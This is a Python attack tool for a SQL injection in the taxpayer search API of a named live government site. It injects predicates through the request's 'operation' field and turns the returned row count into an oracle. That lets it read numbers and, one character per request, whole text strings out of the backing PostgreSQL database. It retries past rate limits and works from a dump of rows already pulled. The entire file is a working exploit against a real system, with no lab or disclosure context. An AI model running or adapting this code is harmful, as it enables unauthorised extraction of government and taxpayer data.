"""Read data from the grp PostgreSQL instance through the count channel.

The injection sits in the WHERE clause of the payerseek query, so the number of
rows the endpoint returns is a function of the predicate we inject.  The base
table holds 209 rows, and the predicate is evaluated row by row, which turns
the row count into a measuring instrument: a condition of the form

    vunp <= <value>

is true for exactly as many rows as there are vunp values below <value>.  The
209 vunp values are known from the dump, so the row count maps back to the
value that produced it — one request per value instead of the eight a binary
search over a boolean oracle would need.

Values are scaled into the vunp range with two literal constants, so the
mapping stays injective for ranges of up to 209 distinct values.

Usage:
  python3 tools/grp/pg_counter.py --value "count(*) FROM pg_catalog.pg_tables"
  python3 tools/grp/pg_counter.py --text "(SELECT string_agg(tablename, ',' ORDER BY tablename) FROM pg_catalog.pg_tables)"
"""
import argparse
import bisect
import json
import os
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
DUMP = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(
    os.path.abspath(__file__)))), "data", "grp", "pg_payerseek.json")
CACHE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pg_counter_cache.json")
GAP = 1.7


def post(operation, name="Владимир", unp="100235551", gap=GAP):
    body = json.dumps({"unp": unp, "name": name, "operation": operation}, ensure_ascii=False)
    for _ in range(12):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "90", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(gap)
            continue
        try:
            doc = json.loads(raw)
        except Exception:
            return {"__raw": raw[:200].decode("utf-8", "replace")}
        if doc.get("status") is not None:
            return {"__error": str(doc.get("message"))[:160], "status": doc.get("status")}
        return {"rows": len(doc.get("payerSeeks") or [])}
    return {"__error": "rate limited"}


def load_unp_values():
    with open(DUMP, encoding="utf-8") as fh:
        data = json.load(fh)
    return sorted(int(r["vunp"]) for r in data["rows"])


class Counter:
    def __init__(self):
        self.v = load_unp_values()
        self.vmin, self.vmax = self.v[0], self.v[-1]
        self.cache = {}
        if os.path.exists(CACHE):
            self.cache = json.load(open(CACHE, encoding="utf-8"))

    def rank(self, x):
        return bisect.bisect_right(self.v, x)

    def scale(self, lo, hi):
        """Constants A and B so that lo..hi map into the vunp range."""
        span = max(hi - lo, 1)
        b = (self.vmax - self.vmin) / span
        a = self.vmin - lo * b
        return a, b

    def _request(self, expression, lo, hi):
        key = f"{expression}|{lo}|{hi}"
        if key in self.cache:
            return self.cache[key]
        a, b = self.scale(lo, hi)
        op = (f"= 'x' OR (vunp <= ({a!r} + ({expression}) * {b!r})) OR '1' =")
        res = post(op)
        if "rows" not in res:
            return None
        self.cache[key] = res["rows"]
        json.dump(self.cache, open(CACHE, "w", encoding="utf-8"))
        return res["rows"]

    def read(self, expression, lo=0, hi=255, wide=False):
        """Read a numeric expression through the row count."""
        span = hi - lo + 1
        if span > 200:                      # too many values for the ranks
            half = span // 2
            hi_val = self.read(expression, lo, lo + half - 1)
            lo_val = self.read(expression, lo + half, hi)
            if hi_val is None or lo_val is None:
                return None
            return hi_val * (span - half) + lo_val
        a, b = self.scale(lo, hi)
        rows = self._request(expression, lo, hi)
        if rows is None:
            return None
        # rank -> candidate values
        cands = []
        for value in range(lo, hi + 1):
            if self.rank(a + value * b) == rows:
                cands.append(value)
        if not cands:
            # the count may be clipped at 209 rows
            clipped = [v for v in range(lo, hi + 1)
                       if self.rank(a + v * b) == min(rows, len(self.v))]
            cands = clipped or [None]
        if len(cands) > 1 and wide:
            # disambiguate with a boolean comparison on the upper bound
            probe = post(f"= 'x' OR (({expression})>={cands[-1]}) OR '1' =")
            if probe.get("rows"):
                return cands[-1]
            return cands[0]
        return cands[len(cands) // 2]

    def read_text(self, expression, max_len=4000, offset=1):
        """Read a text expression, one character per request."""
        text = ""
        for i in range(offset, max_len + 1):
            code = self.read(f"(SELECT ascii(substr({expression},{i},1)))", 1, 255)
            if code is None:
                break
            if code == 0 or code > 0x10FFFF:
                break
            char = chr(code)
            if code == 32 or 32 < code < 127:
                text += char
            elif 0x400 <= code <= 0x4FF:
                text += char
            else:
                text += "?"
            if (i % 20) == 0:
                print(f"  ... {i} chars: {text[-70:]!r}", file=sys.stderr, flush=True)
        return text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--value", help="numeric SQL expression")
    ap.add_argument("--text", help="text SQL expression")
    ap.add_argument("--lo", type=int, default=0)
    ap.add_argument("--hi", type=int, default=255)
    ap.add_argument("--max-len", type=int, default=4000)
    args = ap.parse_args()

    c = Counter()
    if args.value:
        print(c.read(args.value, args.lo, args.hi))
        return 0
    if args.text:
        print(c.read_text(args.text, args.max_len))
        return 0
    ap.error("give --value or --text")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
